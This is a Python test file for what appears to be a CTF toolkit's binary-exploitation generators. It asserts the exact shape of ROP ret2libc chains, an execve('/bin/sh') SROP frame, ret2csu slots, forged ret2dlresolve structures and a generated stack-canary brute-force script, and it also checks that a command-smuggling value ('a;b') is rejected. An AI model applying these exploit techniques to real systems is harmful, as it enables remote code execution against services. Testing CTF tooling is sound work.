#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""test_r20_pwn_tools.py — 第 20 轮 pwn 扩到 16（4 子类×4）：pie_leak_plan / srop_template / ret2csu / ret2dlresolve_template / stack_align / canary_bruteforce 行为测试。"""
import json
import os
import struct
import subprocess
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPTS = os.path.join(ROOT, "scripts")
TMP = tempfile.mkdtemp(prefix="ctfkit-r20-pwn-")


def run(script, *args, with_json=True, timeout=60):
    cmd = [sys.executable, os.path.join(SCRIPTS, script)] + list(args) + (["--json"] if with_json else [])
    p = subprocess.run(cmd, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=timeout, cwd=ROOT)
    return p.returncode, p.stdout, p.stderr


def run_json(script, *args, expect=0):
    code, out, err = run(script, *args)
    assert code == expect, (script, args, code, out[-400:], err[-300:])
    return json.loads(out)


def test_pie_leak_plan():
    j = run_json("pwn/pie_leak_plan.py", "--pie", "on", "--libc", "on", "--relro", "partial", "--canary", "on", "--leak-func", "puts")
    assert j["ok"] and len(j["stages"]) == 2, j
    s1, s2 = j["stages"]
    assert s1["name"] == "stage1_leak_libc" and s1["chain"][0] == "pop rdi; ret" and "puts@got" in s1["chain"][1] and s1["chain"][2] == "puts@plt", s1
    assert "main" in s1["chain"][3] and s2["name"] == "stage2_ret2libc" and s2["chain"][1] == "pop rdi; ret", s2
    assert j["formulas"]["libc_base"] == "leak - libc.symbols['puts']" and "system" in j["formulas"]["system"], j["formulas"]
    assert j["gadgets_needed"] == ["pop rdi; ret", "ret（栈对齐用）"], j["gadgets_needed"]
    assert any("Canary" in n for n in j["notes"]) and any("RELRO partial" in n for n in j["notes"]) and any("PIE 开" in n for n in j["notes"]), j["notes"]
    # 无 libc 分支
    j2 = run_json("pwn/pie_leak_plan.py", "--pie", "off", "--libc", "off", "--relro", "full")
    assert len(j2["stages"]) == 1 and j2["stages"][0]["name"] == "stage1_syscall_chain" and j2["formulas"] == {}, j2
    assert any("RELRO full" in n for n in j2["notes"]) and any("syscall" in n for n in j2["notes"]), j2["notes"]
    assert any("pop rax" in g for g in j2["gadgets_needed"]), j2["gadgets_needed"]


def test_srop_template():
    j = run_json("pwn/srop_template.py", "--rax", "59", "--rdi", "0x404060", "--rip", "0x401100", "--syscall-gadget", "0x40102e")
    assert j["ok"] and j["frame_size"] == 248, j
    snip = j["pwntools_snippet"]
    assert "SigreturnFrame()" in snip and "frame.rax = 59" in snip and "frame.rdi = 0x404060" in snip, snip
    assert "frame.rip = 0x401100" in snip and "p64(0x40102e) + bytes(frame)" in snip, snip
    f = {x["reg"]: x["value"] for x in j["fields"]}
    assert f["rax"] == "59" and f["rdi"] == "0x404060" and f["rip"] == "0x401100" and f["cs"] == "0x33" and f["ss"] == "0x2b", f
    assert len(j["fields"]) >= 30, len(j["fields"])
    assert any("execve" in s for s in j["steps"]) and any("/bin/sh" in s for s in j["steps"]), j["steps"]
    j2 = run_json("pwn/srop_template.py", "--rax", "10", "--rdi", "0x404000", "--rsi", "0x1000", "--rdx", "7")
    assert any("mprotect" in s for s in j2["steps"]) and any("syscall; ret 地址" in n for n in j2["notes"]), (j2["steps"], j2["notes"])
    assert "frame.rax = 10" in j2["pwntools_snippet"], j2["pwntools_snippet"]


def test_ret2csu():
    j = run_json("pwn/ret2csu.py", "--pop-gadget", "0x40123a", "--call-gadget", "0x401220", "--rdi", "0x404060",
                 "--rsi", "0x100", "--rdx", "8", "--func-got", "0x404018", "--ret-target", "0x401100")
    assert j["ok"] and j["count"] == 16 and j["size_bytes"] == 128, j
    vals = [int(s["value"], 16) for s in j["slots"]]
    assert vals[:8] == [0x40123A, 0, 1, 0x404018, 8, 0x100, 0x404060, 0x401220], vals[:8]
    assert vals[8:15] == [0] * 7 and vals[15] == 0x401100, vals[8:]
    chain = bytes.fromhex(j["chain_hex"])
    assert len(chain) == 128 and struct.unpack("<Q", chain[:8])[0] == 0x40123A and struct.unpack("<Q", chain[-8:])[0] == 0x401100, j["chain_hex"][:32]
    # rdi 超过 32 位要报错（mov edi, r13d 截断）
    code, out, _ = run("pwn/ret2csu.py", "--pop-gadget", "0x40123a", "--call-gadget", "0x401220", "--rdi", "0x100000000", "--func-got", "0x404018")
    assert code == 2 and "32 位" in json.loads(out)["error"], out
    assert run("pwn/ret2csu.py", "--pop-gadget", "0", "--call-gadget", "0x401220", "--func-got", "0x404018")[0] == 2


def test_ret2dlresolve_template():
    j = run_json("pwn/ret2dlresolve_template.py", "--bss", "0x404040", "--name", "system", "--plt0", "0x401020", "--reloc-arg", "0x64", "--sym-index", "5", "--rdi-arg", "0x404800")
    assert j["ok"] and j["blob_size"] == 24 + 24 + 7, j
    sym = bytes.fromhex(j["sym_hex"])
    assert len(sym) == 24 and struct.unpack("<I", sym[:4])[0] == 48 and sym[4] == 0x12, sym.hex()
    rela = bytes.fromhex(j["rela_hex"])
    r_info = struct.unpack("<Q", rela[8:16])[0]
    assert (r_info & 0xFFFFFFFF) == 7 and (r_info >> 32) == 5, hex(r_info)
    blob = bytes.fromhex(j["blob_hex"])
    assert blob[48:] == b"system\x00" and j["sym_addr"] == "0x404040" and j["rela_addr"] == "0x404058" and j["str_addr"] == "0x404070", j
    sl = j["stack_slots"]
    assert [s["value"] for s in sl] == ["0x401020", "0x64", "0x0", "0x404800"], sl
    assert "PLT0" in sl[0]["what"] and "reloc_arg" in sl[1]["what"], sl


def test_stack_align():
    j = run_json("pwn/stack_align.py", "--offset", "40")
    assert j["ok"] and j["need_pad_ret"] is False and j["offset_mod16"] == 8 and j["chain_prefix"][0] == "pop rdi; ret", j
    j2 = run_json("pwn/stack_align.py", "--offset", "0x30")
    assert j2["need_pad_ret"] is True and j2["offset_mod16"] == 0 and j2["chain_prefix"][0].startswith("ret"), j2
    j3 = run_json("pwn/stack_align.py", "--offset", "0x2c")
    assert j3["slot_aligned"] is False and "8 的倍数" in j3["warning"] and "need_pad_ret" not in j3 or j3.get("need_pad_ret") is None, j3
    assert run("pwn/stack_align.py", "--offset", "abc")[0] == 2


def test_canary_bruteforce():
    j = run_json("pwn/canary_bruteforce.py", "--host", "10.0.0.5", "--port", "31337", "--fill", "64", "--win", "backdoor")
    assert j["ok"] and j["fill"] == 64 and j["win"] == "backdoor" and j["stats"]["max_attempts"] == 7 * 256, j
    s = j["script"]
    assert "HOST, PORT = \"10.0.0.5\", 31337" in s and "FILL = 64" in s and "WIN = backdoor" in s, s[:400]
    assert "canary = b'\\x00'" in s and "while len(canary) < 8" in s and "for b in range(256)" in s and "p64(WIN)" in s, s
    out = os.path.join(TMP, "bf.py")
    code, outtxt, err = run("pwn/canary_bruteforce.py", "--out", out, with_json=False)
    assert code == 0 and os.path.isfile(out) and "while len(canary) < 8" in open(out, encoding="utf-8").read(), (code, err[:200])
    # 生成的脚本要能通过 py_compile 语法检查
    import py_compile
    py_compile.compile(out, doraise=True)
    assert run("pwn/canary_bruteforce.py", "--port", "70000")[0] == 2
    assert run("pwn/canary_bruteforce.py", "--win", "a;b")[0] == 2


def test_r20_pwn_help():
    for s in ("pie_leak_plan", "srop_template", "ret2csu", "ret2dlresolve_template", "stack_align", "canary_bruteforce"):
        code, out, err = run("pwn/%s.py" % s, "--help", with_json=False)
        assert code == 0 and "usage" in out.lower() and "--json" in out, (s, code, err[:200])


def main():
    tests = [(k, v) for k, v in sorted(globals().items()) if k.startswith("test_") and callable(v)]
    passed, failed = 0, []
    for name, fn in tests:
        try:
            fn(); passed += 1; print("PASS  %s" % name)
        except Exception as e:
            failed.append((name, e)); print("FAIL  %s\n      %s: %s" % (name, type(e).__name__, e))
    print("\n%d passed, %d failed / %d total" % (passed, len(failed), len(tests)))
    return 1 if failed else 0


if __name__ == "__main__":
    sys.exit(main())